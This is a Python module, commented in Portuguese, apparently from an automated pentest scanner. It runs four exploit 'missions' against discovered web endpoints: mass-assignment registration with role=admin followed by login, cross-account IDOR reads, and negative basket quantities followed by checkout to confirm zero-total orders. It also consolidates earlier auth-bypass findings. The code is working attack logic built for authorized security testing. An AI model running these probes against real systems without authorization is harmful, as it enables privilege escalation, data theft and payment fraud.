"""win_conditions_probe.py — missões com condição de vitória por fluxo.

Cada fluxo central deixa de ser "lista de checks" e vira missão: só fecha com
evidência do OBJETIVO atingido (não com "status 200"). Quatro missões:

  1. auth_login_sem_credencial — ADJUDICAÇÃO: o objetivo já foi provado por
     outro probe (SQLi bypass com identidade, JWT forjado aceito, NoSQLi)?
     Consolida em um veredito por fluxo, sem re-explorar.
  2. user_admin_role — mass assignment no registro (role=admin) + LOGIN com a
     conta criada + prova de privilégio no token/resposta. Criar a conta sem
     logar não fecha a missão.
  3. idor_cross_identity — com DUAS identidades (A e B): B lê o objeto de A e o
     conteúdo vem na resposta. Id-swap com uma sessão só é hipótese (bola_probe);
     aqui a prova é cruzada entre proprietários reais.
  4. payment_zero_total — quantidade negativa aceita na própria cesta e, se houver
     endpoint de checkout descoberto, pedido confirmado com total <= 0.

Guardrail: só opera com contas/recursos descartáveis da própria plataforma;
nunca toca objeto de terceiros para além da leitura de prova (mesma disciplina
do bola_probe).
"""
from __future__ import annotations

import base64
import json
import re
import uuid
from typing import Any

import httpx

_TIMEOUT = httpx.Timeout(connect=6.0, read=12.0, write=6.0, pool=6.0)

_AUTH_BYPASS_KINDS = {
    "sqli_login_bypass_identity",
    "alg_none",
    "rs256_hs256_confusion",
    "weak_secret",
    "unsigned_tamper",
    "nosql_login_bypass",
    "default_credentials_success",
    "type_juggling_auth_bypass",
}
_REGISTER_PATH = re.compile(r"register|signup|sign-up|/users/?$|/accounts/?$", re.I)
_LOGIN_PATH = re.compile(r"login|signin|sign-in|auth", re.I)
_BASKET_PATH = re.compile(r"basket|cart|checkout|order", re.I)
_BASKET_ITEM_PATH = re.compile(r"(basket|cart)[\w/]*item|item[\w/]*(basket|cart)", re.I)
_PATH_ID = re.compile(r"/(\d{1,12})(?=/|$|\?)")
_NEG_QTY_RE = re.compile(r'"(?:quantity|qty)"\s*:\s*(-\d+)')
_TOTAL_RE = re.compile(r'"(?:total|totalPrice|total_price|amount)"\s*:\s*"?(-?\d+(?:\.\d+)?)"?')
_ORDER_CONFIRM_RE = re.compile(r'"(?:orderId|order_id|orderConfirmation|confirmation|cid)"\s*:')
_ORDER_ID_RE = re.compile(r'"(?:orderConfirmation|orderId|order_id)"\s*:\s*"([^"]+)"')


def _decode_jwt_payload(token: str) -> dict[str, Any]:
    try:
        parts = token.split(".")
        if len(parts) < 2:
            return {}
        padded = parts[1] + "=" * (-len(parts[1]) % 4)
        return json.loads(base64.urlsafe_b64decode(padded.encode()))
    except Exception:  # noqa: BLE001
        return {}


def _disposable_email() -> str:
    return f"pentest.{uuid.uuid4().hex[:8]}@scriptkiddo.test"


def _default_request(method: str, url: str, headers: dict | None, json_body: Any) -> tuple[int, str]:
    with httpx.Client(timeout=_TIMEOUT, verify=False, follow_redirects=True) as client:
        resp = client.request(method, url, headers=headers or {}, json=json_body)
        return resp.status_code, resp.text or ""


def adjudicate_auth_bypass(finding_kinds: list[str]) -> dict[str, Any]:
    """Missão 1 — passiva: consolida provas já produzidas pelos probes de auth."""
    hits = sorted(set(finding_kinds) & _AUTH_BYPASS_KINDS)
    if hits:
        return {
            "win": True, "flow": "auth_login_sem_credencial",
            "evidence": (
                f"Login sem credencial válida PROVADO por {len(hits)} vetor(es): "
                f"{', '.join(hits)}. O objetivo da missão de autenticação está cumprido "
                f"(evidências nos findings correspondentes)."
            ),
            "via": hits,
        }
    return {"win": False, "flow": "auth_login_sem_credencial"}


def verify_admin_role(
    register_url: str,
    login_url: str,
    *,
    request_fn: Any = None,
) -> dict[str, Any]:
    """Missão 2 — cria conta com role admin via mass assignment E loga com ela.

    request_fn(method, url, headers, json_body) -> (status, body)."""
    req = request_fn or _default_request
    result: dict[str, Any] = {"win": False, "flow": "user_admin_role", "attempts": 0}
    if not register_url or not login_url:
        result["note"] = "sem endpoint de registro/login descoberto."
        return result

    email = _disposable_email()
    password = f"Skd!{uuid.uuid4().hex[:10]}"
    variants = (
        {"email": email, "password": password, "passwordRepeat": password, "role": "admin"},
        {"email": email, "password": password, "passwordRepeat": password, "isAdmin": True},
        {"email": email, "password": password, "passwordRepeat": password, "roles": ["admin"]},
    )
    registered = False
    for payload in variants:
        status, body = req("POST", register_url, {"Content-Type": "application/json"}, payload)
        result["attempts"] += 1
        if status in range(200, 300) or status == 201:
            registered = True
            break
    if not registered:
        result["note"] = "registro com campos privilegiados rejeitado em todas as variantes."
        return result

    # A missão exige LOGIN com a conta criada — registro sem login não fecha.
    status_l, body_l = req(
        "POST", login_url, {"Content-Type": "application/json"},
        {"email": email, "password": password},
    )
    result["attempts"] += 1
    if status_l not in range(200, 300):
        result["note"] = f"conta criada mas login falhou (HTTP {status_l}) — privilégio não comprovado."
        result["partial"] = "account_created_no_login"
        return result

    token = ""
    try:
        parsed = json.loads(body_l)
        auth = parsed.get("authentication") if isinstance(parsed, dict) else None
        if isinstance(auth, dict):
            token = str(auth.get("token") or "")
        if not token and isinstance(parsed, dict):
            token = str(parsed.get("token") or "")
    except Exception:  # noqa: BLE001
        pass
    jwt_payload = _decode_jwt_payload(token) if token else {}
    claims = dict(jwt_payload.get("data") or jwt_payload) if isinstance(jwt_payload, dict) else {}
    role = str(claims.get("role") or "").lower()
    is_admin = role == "admin" or bool(claims.get("isAdmin")) or '"role":"admin"' in body_l.replace(" ", "")

    if is_admin:
        result["win"] = True
        result["severity"] = "critical"
        result["evidence"] = (
            f"Mass assignment no registro ({register_url}) criou a conta {email} com "
            f"role=admin e o LOGIN com ela foi efetuado — token emitido com "
            f"role={claims.get('role')!r}. Qualquer visitante se auto-promove a "
            f"administrador: controle total da aplicação."
        )
    else:
        result["note"] = (
            f"conta criada e login efetuado, mas o token não carrega role admin "
            f"(role={claims.get('role')!r}) — servidor ignorou o campo privilegiado."
        )
        result["partial"] = "login_ok_no_admin_role"
    result["created_email"] = email
    return result


def verify_cross_identity_idor(
    object_urls: list[str],
    session_a: dict[str, str],
    session_b: dict[str, str],
    *,
    request_fn: Any = None,
) -> dict[str, Any]:
    """Missão 3 — B lê o objeto de A com prova de conteúdo.

    session_a/session_b: headers de auth de duas identidades distintas.
    object_urls: URLs com id numérico acessíveis por A (objetos de A)."""
    req = request_fn or _default_request
    result: dict[str, Any] = {"win": False, "flow": "idor_cross_identity", "attempts": 0}
    if not session_a or not session_b:
        result["note"] = "requer duas sessões válidas (identity_provisioning)."
        return result
    for url in object_urls[:8]:
        result["attempts"] += 1
        status_a, body_a = req("GET", url, session_a, None)
        if status_a != 200 or not body_a:
            continue
        status_b, body_b = req("GET", url, session_b, None)
        if status_b != 200 or not body_b:
            continue
        # Controle: o objeto vizinho de B (id±1) NÃO deve ser o mesmo conteúdo —
        # garante que B não está apenas lendo o próprio objeto por coincidência.
        swapped = _PATH_ID.search(url)
        control_body = ""
        if swapped:
            control_url = url[:swapped.start(1)] + str(int(swapped.group(1)) + 1) + url[swapped.end(1):]
            status_c, control_body = req("GET", control_url, session_b, None)
            result["attempts"] += 1
        shared = len(set(re.findall(r'"[A-Za-z_][\w\-]*"\s*:', body_a)) &
                     set(re.findall(r'"[A-Za-z_][\w\-]*"\s*:', body_b)))
        if shared >= 2 and body_b != control_body:
            snippet = re.sub(r"\s+", " ", body_b)[:160]
            result["win"] = True
            result["severity"] = "high"
            result["evidence"] = (
                f"Leitura cruzada A→B comprovada em {url}: a identidade B recebeu HTTP 200 "
                f"com o objeto de A ({len(body_b)} bytes, {shared} campos estruturais em comum "
                f"com a leitura de A) e conteúdo distinto do controle vizinho. "
                f"Trecho: {snippet!r}."
            )
            result["endpoint"] = url
            return result
    result["note"] = f"{result['attempts']} testes com 2 identidades — nenhuma leitura cruzada. Não comprovado."
    return result


def _total_for_order(body: str, order_id: str) -> float | None:
    """Localiza o pedido no histórico e devolve o total cobrado."""
    try:
        parsed = json.loads(body)
        entries = parsed.get("data") if isinstance(parsed, dict) else parsed
        if isinstance(entries, dict):
            entries = [entries]
        for entry in entries or []:
            if isinstance(entry, dict) and str(entry.get("orderId") or entry.get("order_id") or "") == order_id:
                for key in ("totalPrice", "total", "total_price", "amount"):
                    if entry.get(key) is not None:
                        return float(entry[key])
    except Exception:  # noqa: BLE001
        pass
    return None


def verify_zero_total(
    basket_item_urls: list[str],
    checkout_urls: list[str],
    session: dict[str, str],
    *,
    basket_id: int | None = None,
    order_history_urls: list[str] | None = None,
    request_fn: Any = None,
) -> dict[str, Any]:
    """Missão 4 — quantidade negativa aceita; checkout com total <= 0 fecha o pedido."""
    req = request_fn or _default_request
    result: dict[str, Any] = {"win": False, "flow": "payment_zero_total", "attempts": 0}
    if not session:
        result["note"] = "requer sessão válida."
        return result

    accepted_url = ""
    accepted_body = ""
    bodies = (
        {"quantity": -1},
        {"ProductId": 1, "BasketId": basket_id or 1, "quantity": -100},
        {"quantity": -100},
    )
    for url in basket_item_urls[:6]:
        method = "PUT" if _PATH_ID.search(url) else "POST"
        for body in bodies:
            payload = dict(body)
            if basket_id and "BasketId" in payload:
                payload["BasketId"] = basket_id
            status, resp_body = req(method, url, {**session, "Content-Type": "application/json"}, payload)
            result["attempts"] += 1
            if status in range(200, 300) and _NEG_QTY_RE.search(resp_body or ""):
                accepted_url, accepted_body = url, resp_body
                break
        if accepted_url:
            break
    if not accepted_url:
        result["note"] = f"{result['attempts']} tentativas — quantidade negativa rejeitada. Não comprovado."
        return result

    result["win"] = True
    result["severity"] = "high"
    result["evidence"] = (
        f"Cesta própria aceitou quantidade NEGATIVA em {accepted_url}: "
        f"{_NEG_QTY_RE.search(accepted_body).group(0)}. O servidor recalcula totais "
        f"sobre estado impossível — base para pedido com valor zerado/negativo."
    )
    result["endpoint"] = accepted_url

    # Fechamento: checkout só em endpoint descoberto, com a sessão própria.
    for url in checkout_urls[:3]:
        status, body = req("POST", url, {**session, "Content-Type": "application/json"}, {})
        result["attempts"] += 1
        if status not in range(200, 300):
            continue
        total = _TOTAL_RE.search(body or "")
        confirmed = _ORDER_CONFIRM_RE.search(body or "")
        if not confirmed:
            continue
        total_value = float(total.group(1)) if total else None
        # A confirmação pode não trazer o total — nesse caso consulta o
        # histórico de pedidos pelo orderId retornado.
        if total_value is None:
            order_id = ""
            m = _ORDER_ID_RE.search(body or "")
            if m:
                order_id = m.group(1)
            for hist_url in (order_history_urls or [])[:3]:
                if not order_id:
                    break
                status_h, body_h = req("GET", hist_url, session, None)
                result["attempts"] += 1
                if status_h == 200:
                    total_value = _total_for_order(body_h or "", order_id)
                    if total_value is not None:
                        break
        if total_value is not None and total_value <= 0:
            result["severity"] = "critical"
            result["evidence"] = (
                f"Pedido FECHADO com total manipulado: checkout em {url} confirmou o "
                f"pedido ({confirmed.group(0)}) com total={total_value} após quantidade "
                f"negativa aceita em {accepted_url}. Win condition de pagamentos cumprida."
            )
            result["endpoint"] = url
            break
    return result


def run_win_conditions_for_scan(db, job, *, execution_context: str = "external") -> dict:
    """Coleta sessões/endpoints/findings do scan e executa as 4 missões."""
    from app.models.models import Finding, OffensiveEndpoint

    from app.services.auth_session_manager import AuthSessionManager

    result: dict[str, Any] = {"missions": {}, "findings_created": 0}

    # ── Missão 1 (adjudicação): kinds já confirmados neste scan ────────────
    kinds: list[str] = []
    try:
        for (det,) in (
            db.query(Finding.details)
            .filter(Finding.scan_job_id == job.id)
            .order_by(Finding.id.asc())
            .limit(1500)
            .all()
        ):
            if isinstance(det, dict):
                kind = str(det.get("kind") or det.get("attack") or "")
                if kind:
                    kinds.append(kind)
    except Exception:  # noqa: BLE001
        pass
    mission1 = adjudicate_auth_bypass(kinds)
    result["missions"]["auth_login_sem_credencial"] = mission1

    # ── Sessões e endpoints para as missões ativas ─────────────────────────
    materials = []
    try:
        materials = AuthSessionManager(db, job).list_material(limit=2)
    except Exception:  # noqa: BLE001
        materials = []
    session_headers = []
    for m in materials:
        headers = dict(m.headers)
        if getattr(m, "cookies", None) and "Cookie" not in headers:
            headers["Cookie"] = "; ".join(f"{k}={v}" for k, v in m.cookies.items())
        if headers:
            session_headers.append(headers)

    endpoints = (
        db.query(OffensiveEndpoint)
        .filter(OffensiveEndpoint.scan_job_id == job.id)
        .order_by(OffensiveEndpoint.id.asc())
        .limit(600)
        .all()
    )
    # O inventário pode registrar só GETs (crawl) — os probes emitem os
    # próprios POSTs, então o que importa é o path canônico. Registro/login
    # são escolhidos por score; cesta/checkout aceitam qualquer método.
    register_candidates: list[tuple[int, str]] = []
    login_candidates: list[tuple[int, str]] = []
    object_urls: list[str] = []
    basket_item_urls: list[str] = []
    checkout_urls: list[str] = []
    order_history_urls: list[str] = []
    for ep in endpoints:
        url = str(getattr(ep, "url", "") or "")
        method = str(getattr(ep, "method", "GET") or "GET").upper()
        if _REGISTER_PATH.search(url) and not re.search(r"saveloginip|last-login|login-ip", url, re.I):
            score = (2 if method == "POST" else 0) + (
                3 if re.search(r"/api/users/?$|/users/?$", url, re.I) else 0
            ) + (2 if re.search(r"register|signup", url, re.I) else 0)
            register_candidates.append((score, url))
        if _LOGIN_PATH.search(url) and not re.search(r"saveloginip|last-login|login-ip", url, re.I):
            score = (2 if method == "POST" else 0) + (
                3 if re.search(r"/user/login|/auth/login|/login$|/signin$", url, re.I) else 0
            )
            login_candidates.append((score, url))
        if method == "GET" and _PATH_ID.search(url):
            object_urls.append(url)
        if _BASKET_ITEM_PATH.search(url):
            basket_item_urls.append(url)
        if "checkout" in url.lower():
            checkout_urls.append(url)
        if method == "GET" and re.search(r"order-history|/orders\b", url, re.I):
            order_history_urls.append(url)
    register_candidates.sort(key=lambda row: -row[0])
    login_candidates.sort(key=lambda row: -row[0])
    register_url = register_candidates[0][1] if register_candidates else ""
    login_url = login_candidates[0][1] if login_candidates else ""

    # ── Missão 2: admin role via mass assignment ───────────────────────────
    mission2 = verify_admin_role(register_url, login_url)
    result["missions"]["user_admin_role"] = mission2

    # ── Missão 3: IDOR cruzado A→B ─────────────────────────────────────────
    mission3 = verify_cross_identity_idor(
        object_urls,
        session_headers[0] if session_headers else {},
        session_headers[1] if len(session_headers) > 1 else {},
    )
    result["missions"]["idor_cross_identity"] = mission3

    # ── Missão 4: pedido com total zerado ──────────────────────────────────
    basket_id = None
    if session_headers:
        authz = session_headers[0].get("Authorization", "")
        token = authz.split(" ", 1)[1] if " " in authz else authz
        claims = _decode_jwt_payload(token)
        data = claims.get("data") if isinstance(claims.get("data"), dict) else claims
        try:
            basket_id = int(data.get("bid")) if data.get("bid") is not None else None
        except (TypeError, ValueError):
            basket_id = None
    # Fallback convencional: o histórico costuma viver ao lado do checkout.
    for url in checkout_urls:
        origin = url.split("/rest/", 1)[0].split("/api/", 1)[0]
        for candidate in (f"{origin}/rest/order-history", f"{origin}/rest/order-history/orders"):
            if candidate not in order_history_urls:
                order_history_urls.append(candidate)
    mission4 = verify_zero_total(
        basket_item_urls, checkout_urls,
        session_headers[0] if session_headers else {},
        basket_id=basket_id,
        order_history_urls=order_history_urls,
    )
    result["missions"]["payment_zero_total"] = mission4

    # ── Persistência: só wins (evidência objetiva) ─────────────────────────
    raw = []
    for mission in (mission1, mission2, mission3, mission4):
        if not mission.get("win"):
            continue
        raw.append({
            "title": f"Win condition atingida ({mission['flow']})",
            "severity": mission.get("severity", "high"),
            "risk_score": 9 if mission.get("severity") == "critical" else 8,
            "details": {
                "tool": "win_conditions_probe",
                "asset": mission.get("endpoint") or str(getattr(job, "target_query", "") or ""),
                "matched_at": mission.get("endpoint") or "",
                "kind": f"win_{mission['flow']}",
                "evidence": mission.get("evidence"),
                "owasp_category": "A04:2021 Insecure Design / A01:2021 Broken Access Control",
                "verification_status": "confirmed",
                "vuln_family": "business_logic",
                "execution_context": str(execution_context or "external"),
                "discovery_method": "missão orientada a objetivo (win condition por fluxo)",
            },
        })
    if raw:
        try:
            from app.services.findings_extractor import persist_finding_dicts

            result["findings_created"] = persist_finding_dicts(
                db, job, raw, default_tool="win_conditions_probe",
                default_target=str(getattr(job, "target_query", "") or ""), source_item=None,
            )
        except Exception:  # noqa: BLE001
            pass
    result["wins"] = [m["flow"] for m in (mission1, mission2, mission3, mission4) if m.get("win")]
    return result
